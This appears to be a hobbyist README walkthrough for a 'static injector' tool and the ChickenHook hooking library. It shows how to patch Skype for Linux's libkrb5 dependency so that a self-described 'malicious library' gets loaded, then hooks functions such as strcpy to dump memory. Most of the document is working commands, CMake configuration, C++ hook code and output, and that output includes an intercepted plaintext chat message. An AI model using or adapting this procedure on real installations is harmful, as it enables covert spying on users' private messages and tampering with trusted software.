# Introduction

# Example
### 1. Analyze the binary structure of our victim

To use static injector, we first have to analyze the target binary and it's dependency structure.
The idea is to inject chickenhook into one of it's dependencies. By doing this, we don't have to modify the binary itself.

To check the dependencies we use the ldd command:

```
ldd -v /usr/share/skypeforlinux/skypeforlinux
```
In the output we search for dependencies and sub dependencies so that we can inject between of them.
Output:

```
                linux-vdso.so.1 (0x00007ffdd63eb000)
        libnode.so => /usr/share/skypeforlinux/libnode.so (0x00007fdb5527b000)
        [...]
                libc.so.6 (GLIBC_2.3) => /lib/x86_64-linux-gnu/libc.so.6
        /usr/lib/x86_64-linux-gnu/libkrb5.so.3 :
                libresolv.so.2 (GLIBC_2.2.5) => /lib/x86_64-linux-gnu/libresolv.so.2
                libresolv.so.2 (GLIBC_2.9) => /lib/x86_64-linux-gnu/libresolv.so.2
                libk5crypto.so.3 (k5crypto_3_MIT) => /usr/lib/x86_64-linux-gnu/libk5crypto.so.3
                libkrb5support.so.0 (krb5support_0_MIT) => /usr/lib/x86_64-linux-gnu/libkrb5support.so.0
                libkeyutils.so.1 (KEYUTILS_1.0) => /lib/x86_64-linux-gnu/libkeyutils.so.1
                libkeyutils.so.1 (KEYUTILS_1.5) => /lib/x86_64-linux-gnu/libkeyutils.so.1
                libkeyutils.so.1 (KEYUTILS_0.3) => /lib/x86_64-linux-gnu/libkeyutils.so.1
                libc.so.6 (GLIBC_2.14) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.8) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.16) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.4) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.3.4) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.2.5) => /lib/x86_64-linux-gnu/libc.so.6
                libc.so.6 (GLIBC_2.3) => /lib/x86_64-linux-gnu/libc.so.6
        /usr/lib/x86_64-linux-gnu/libk5crypto.so.3:
                libkrb5support.so.0 (krb5support_0_MIT) => /usr/lib/x86_64-linux-gnu/libkrb5support.so.0
                [...]

```

Let's have a look at libkrb5.so.3 and it's dependency libkrb5support.so.0 .

Our plan is to use Static injector to inject our library between those.

So the relationship before:

```
libkrb5.so.3 => libkrb5support.so.0
```

And here what we're going to reach:

```
libkrb5.so.3 => libaaaaaaaaaaaaa.so => libkrb5support.so.0
```

### 2. Retrieve information about the library we're going to "replace"

```
readelf -a /usr/lib/x86_64-linux-gnu/libkrb5support.so.0
```

In the output we can see that there are only about 90 symbol exported

```
   143: 0000000000005e70    57 FUNC    GLOBAL DEFAULT   13 k5_json_retain@@krb5support_0_MIT
   144: 0000000000003c00     5 FUNC    GLOBAL DEFAULT   13 krb5int_free_plugin_dir_d@@krb5support_0_MIT
   145: 00000000000065d0   116 FUNC    GLOBAL DEFAULT   13 k5_json_string_unbase64@@krb5support_0_MIT
```

We need to define this symbols in our binary because libkrb5.so.3 expects this symbols. If the dependency to replace has too much symbols you better search for an alternative.


### 3. Replace dependency and generate symbol cpp file
Now we're going to use static injector to change the dependencies and generate the cpp file. 
You can read how to build static injector in the README file.

#### 1. Create a working space in static injector:
```
cd linuxTest/
cp -R exampleAttack skypeAttack
cd ../build/linuxTest
make
cd skypeAttack
```
#### 2. Copy the target library (libkrb5.so.3) into your working space:

```
 cp /usr/lib/x86_64-linux-gnu/libkrb5.so.3 .
```

#### 3. Run static injector:

```
../staticInjector libkrb5.so.3 libkrb5support.so.0 /usr/lib/x86_64-linux-gnu/libkrb5support.so.0
```

Output:
```
[...]
Adding: <krb5int_free_plugin_dir_data> type<b> st_value<3c00> st_info<12> st_other<7f083cf4a080>
Adding: <k5_json_string_unbase64> type<b> st_value<65d0> st_info<12> st_other<0>
Symbol hooks generation finished
```
This generated a file named:
```
libkrb5support.so.0.cpp
```
This file contains the symbols we have to export within our malicious library.

### 4. Add symbols to your library

In CMakeLists.txt in linuxTest/skypeAttack you have to add the "libkrb5support.so.0.cpp" entry to add_library:

```
add_library (skypeAttack SHARED
        hook.cpp
        libkrb5support.so.0.cpp
        )
```

Also don't forget to rename the library from exampleAttack to skypeAttack

You're CMakeLists.txt should look like this:

```
cmake_minimum_required(VERSION 3.4.1)

add_library (skypeAttack SHARED
        hook.cpp
        libkrb5support.so.0.cpp
        )

target_include_directories(skypeAttack PUBLIC
        ${CMAKE_SOURCE_DIR}/artifacts/ChickenHook/${CMAKE_LIBRARY_ARCHITECTURE}/include/
        )
target_link_libraries(skypeAttack
        # add chickenhook here
        ${CMAKE_SOURCE_DIR}/artifacts/ChickenHook/${CMAKE_LIBRARY_ARCHITECTURE}/lib/libChickenHook.a
        dl
        pthread
        )

set_property(TARGET skypeAttack PROPERTY CXX_STANDARD 11)
set_property(TARGET skypeAttack PROPERTY POSITION_INDEPENDENT_CODE ON)
```

### 5. build your library

change back to build/linuxTest/skypeAttack
and run again make

```
make
```

output:
```
[...]
[100%] Built target skypeAttack
```

### 6. Change libskypeAttack.so name

Now we have to rename our malicious library to the name staticInjector generated for us. Let's have a look into libkrb5.so's dependency table:
```
ldd libkrb5.so.3
```

output:
```
        linux-vdso.so.1 (0x00007ffc0d9e4000)
        libk5crypto.so.3 => /usr/lib/x86_64-linux-gnu/libk5crypto.so.3 (0x00007f8916a6d000)
        libcom_err.so.2 => /lib/x86_64-linux-gnu/libcom_err.so.2 (0x00007f8916869000)
        libaaaaaaaaaaaaa.so => not found
        libkeyutils.so.1 => /lib/x86_64-linux-gnu/libkeyutils.so.1 (0x00007f8916665000)
        libresolv.so.2 => /lib/x86_64-linux-gnu/libresolv.so.2 (0x00007f891644a000)
        libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f8916059000)
        libkrb5support.so.0 => /usr/lib/x86_64-linux-gnu/libkrb5support.so.0 (0x00007f8915e4e000)
        libpthread.so.0 => /lib/x86_64-linux-gnu/libpthread.so.0 (0x00007f8915c2f000)
        /lib64/ld-linux-x86-64.so.2 (0x00007f8916f75000)
        libdl.so.2 => /lib/x86_64-linux-gnu/libdl.so.2 (0x00007f8915a2b000)

```

staticInjector generated the name "libaaaaaaaaaaaaa.so", so let's rename our library:

```
cp libskypeAttack.so libaaaaaaaaaaaaa.so
```

Now add your folder to LD_LIBRARY_PATH:

```
 export LD_LIBRARY_PATH=$LD_LIBRARY_PATH:$(pwd)
```

> Instead you can copy libaaaaaaaaaaaaa.so into /usr/lib/x86_64-linux-gnu/ but be careful! This can break your OS!

### 7. Start skype
Now run

```
/usr/share/skypeforlinux/skypeforlinux
```

You should see output like:

```
/usr/share/skypeforlinux/skypeforlinux: libaaaaaaaaaaaaa.so: no version information available (required by libkrb5.so.3)
You are hacked 2096
installHooks <2097> <(null)>
Waiting for hooks... 
/usr/share/skypeforlinux/skypeforlinux: libaaaaaaaaaaaaa.so: no version information available (required by libkrb5.so.3)
You are hacked 2099
installHooks <2100> <true>
[...]
```

and after a while you should see output like:

```
[...]
00F0 : _.[.rH...cIa...H 5F 0B 5B D8 72 48 F9 D6 E2 63 49 61 80 C2 FF 48 
0100 : @>.I...U...%.1.. 40 3E F7 49 FB 03 0C 55 87 04 B4 25 A5 31 F9 A0 
0110 : .......x...|..(. 94 DD 18 12 96 86 8B 78 EE 8B FC 7C C2 FB 28 C6 
0120 : ....GtKX...q.... AA E5 89 98 47 74 4B 58 88 B2 CB 71 DF FE D5 BE 
0130 : ........{...o... EC E0 98 A0 DA 96 B8 F4 7B 05 B2 AA 6F 98 A5 D6 
0140 : I...3.e.o...T.'. 49 1E 03 92 33 97 65 92 6F 8C B2 0B 54 03 27 D1 
0150 : `..A.o_..i.*.... 60 E6 F8 41 E0 6F 5F 1F 94 69 D1 2A F9 A3 8D BE 
0160 : ....Q...2-.X'6 W F1 A8 16 FA 51 0D E6 F7 32 2D AE 58 27 36 20 57 
0170 : Z&......x..0.epc 5A 26 B3 CA AA CA EB F8 78 DC C0 30 AA 65 70 63 
[...]
```

Now let's write a message in skype "ok it seems to work nicely" from [YOU] to [YOUR PARTNER]
and you'll be able to read the message:

```
0020 : 2759471","compos 32 37 35 39 34 37 31 22 2C 22 63 6F 6D 70 6F 73 
0030 : etime":"2019-11- 65 74 69 6D 65 22 3A 22 32 30 31 39 2D 31 31 2D 
0040 : 12T17:53:48.167Z 31 32 54 31 37 3A 35 33 3A 34 38 2E 31 36 37 5A 
0050 : ","content":"ok  22 2C 22 63 6F 6E 74 65 6E 74 22 3A 22 6F 6B 20 
0060 : it seems to work 69 63 68 20 73 63 68 61 75 20 6D 61 6C 20 64 65 
0070 :  nicely","messag 20 6C 6F 67 20 41 41 22 2C 22 6D 65 73 73 61 67 
0080 : etype":"RichText 65 74 79 70 65 22 3A 22 52 69 63 68 54 65 78 74 
0090 : ","contenttype": 22 2C 22 63 6F 6E 74 65 6E 74 74 79 70 65 22 3A 
00A0 : "text","imdispla 22 74 65 78 74 22 2C 22 69 6D 64 69 73 70 6C 61 
00B0 : yname":"[YOU]","receiverdi 6F 74 68 22 2C 22 72 65 63 65 69 76 65 72 64 69 
00D0 : splayname":"[YOUR PARTNER]"}.. 74 72 69 20 4D 61 74 74 68 65 69 73 22 7D D7 FC 
```

### 8. Analyze skype and extend hooks
Now we're injected into skype and able to write other hooks and hacks.

Therefore you can extend hook.cpp with other hooks, in this case strcpy:

```
void *installHooks(void *) { // install hooks only once!
    char *hinit = getenv("HINIT");
    printf("installHooks <%ld> <%s>\n", gettid(), hinit);
    [...]

    if (hinit == nullptr) {
        [...]

        ChickenHook::Hooking::getInstance().hook((void *) &strcpy, (void *) &my_strcpy);
        [...]
    }

    return nullptr;
}
```

and here the my_strcpy:

```
char *my_strcpy(char *__dst, const char *__src) {
    printf("strcpy called [-] ");
    hex_dump(__src, strlen(__src), std::cout);
    char *res = nullptr;
    ChickenHook::Trampoline trampoline;
    if (ChickenHook::Hooking::getInstance().getTrampolineByAddr((void *) &strcpy, trampoline)) {
        printf("hooked function call original function");
        // printLines(hexdump(static_cast<const uint8_t *>(__buf), __count, "read"));
        trampoline.copyOriginal();
        res = strcpy(__dst, __src);
        trampoline.reinstall();
        return res;
    } else {
        printf("hooked function cannot call original function");
    }
    return res;
}
```
Read more in ChickenHook about it: https://github.com/ChickenHook/ChickenHook
# That's it!
> Have fun and feel free to join our community!